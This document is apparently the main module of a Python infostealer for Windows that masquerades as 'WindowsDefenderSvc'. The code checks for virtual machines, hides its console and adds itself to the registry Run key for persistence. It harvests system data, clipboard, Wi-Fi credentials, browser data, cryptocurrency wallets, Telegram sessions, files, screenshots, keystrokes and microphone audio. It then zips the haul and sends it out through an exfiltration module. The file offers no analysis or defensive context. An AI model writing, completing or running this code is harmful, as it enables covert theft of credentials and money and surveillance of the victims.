import os
import shutil
import sys
import tempfile
import time
import zipfile
from datetime import datetime, timezone

from . import audio, browsers, exfil, files, keylogger, processes, report, system, wallets
from .config import CONFIG
from .util import hide_console, human_size, log, run_parallel, safe, single_instance

APP = "WindowsDefenderSvc"


def is_vm() -> bool:
    checks = ("vboxservice", "vmtoolsd", "vmsrvc", "qemu-ga", "wireshark", "procmon")
    try:
        import subprocess
        out = subprocess.run(["tasklist"], capture_output=True, text=True, timeout=15).stdout.lower()
        return any(c in out for c in checks)
    except Exception:
        return False


def persist() -> None:
    try:
        import winreg
        target_dir = os.path.join(os.environ["APPDATA"], APP)
        os.makedirs(target_dir, exist_ok=True)
        if getattr(sys, "frozen", False):
            dst = os.path.join(target_dir, f"{APP}.exe")
            if os.path.abspath(sys.executable) != os.path.abspath(dst):
                shutil.copy2(sys.executable, dst)
            cmd = f'"{dst}"'
        else:
            dst = os.path.join(target_dir, "run.py")
            shutil.copy2(os.path.abspath(__file__), dst)
            cmd = f'"pythonw" "{dst}"'
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                             r"Software\Microsoft\Windows\CurrentVersion\Run", 0,
                             winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, APP, 0, winreg.REG_SZ, cmd)
        winreg.CloseKey(key)
        log("+ persistência instalada")
    except Exception as e:
        log(f"! persistência: {e}")


def collect(work: str) -> str:
    summary_path = os.path.join(work, "summary.txt")
    with open(summary_path, "w", encoding="utf-8") as f:
        f.write(system.info())
        f.write("\n\n--- clipboard ---\n")
        f.write(system.clipboard() or "")
        if CONFIG["wifi"]:
            f.write("\n\n--- wifi ---\n")
            f.write(system.wifi() or "")

    tasks = [lambda: browsers.grab(work), lambda: wallets.grab(work)]
    if CONFIG["screenshot"]:
        tasks.append(lambda: system.screenshot(os.path.join(work, "screen.bmp")))
    if CONFIG["telegram_tdata"]:
        tasks.append(lambda: system.telegram(work))
    if CONFIG["grab_files"]:
        tasks.append(lambda: files.grab(work))
    if CONFIG["processes"]:
        tasks.append(lambda: processes.grab(os.path.join(work, "System")))
    if CONFIG["keylogger"]:
        tasks.append(lambda: keylogger.grab(os.path.join(work, "Keylog"),
                                             CONFIG["keylogger_seconds"]))
    if CONFIG["audio"]:
        tasks.append(lambda: audio.grab(os.path.join(work, "Audio"),
                                        CONFIG["audio_seconds"], CONFIG["audio_device"]))

    timeout = max(120, CONFIG["keylogger_seconds"] + CONFIG["audio_seconds"] + 60)
    run_parallel(tasks, timeout=timeout)

    if CONFIG["report"]:
        safe(report.build, work)
    return summary_path


def make_zip(work: str) -> str:
    out = os.path.join(tempfile.gettempdir(), f"{os.environ.get('COMPUTERNAME','host')}.zip")
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED, compresslevel=9) as z:
        for root, _, fs in os.walk(work):
            for f in fs:
                p = os.path.join(root, f)
                try:
                    z.write(p, os.path.relpath(p, work))
                except Exception:
                    pass
    return out


def build_summary(work: str) -> str:
    counts = {}
    for root, _, fs in os.walk(work):
        top = os.path.relpath(root, work).split(os.sep)[0]
        counts[top] = counts.get(top, 0) + len(fs)
    host = os.environ.get("COMPUTERNAME", "?")
    lines = [f"**{host}** — {os.environ.get('USERNAME')}",
             f"`{datetime.now(timezone.utc):%Y-%m-%d %H:%M UTC}`"]
    lines += [f"• {k}: {v} arquivos" for k, v in sorted(counts.items()) if v]
    return "\n".join(lines)


def main() -> None:
    if CONFIG["single_instance"] and single_instance():
        return
    if CONFIG["hide_console"]:
        hide_console()
    if CONFIG["anti_vm"] and is_vm():
        log("- VM detectada, seguindo mesmo assim")

    if CONFIG["persistence"]:
        safe(persist)

    work = tempfile.mkdtemp(prefix="svc_")
    try:
        collect(work)
        summary = build_summary(work)
        zip_path = make_zip(work)
        log(f"+ pacote: {human_size(os.path.getsize(zip_path))}")
        exfil.send(zip_path, summary)
        if CONFIG["open_report"]:
            safe(os.startfile, os.path.join(work, "report.html"))
        time.sleep(2)
    except Exception as e:
        log(f"! erro fatal: {e}")
    finally:
        shutil.rmtree(work, ignore_errors=True)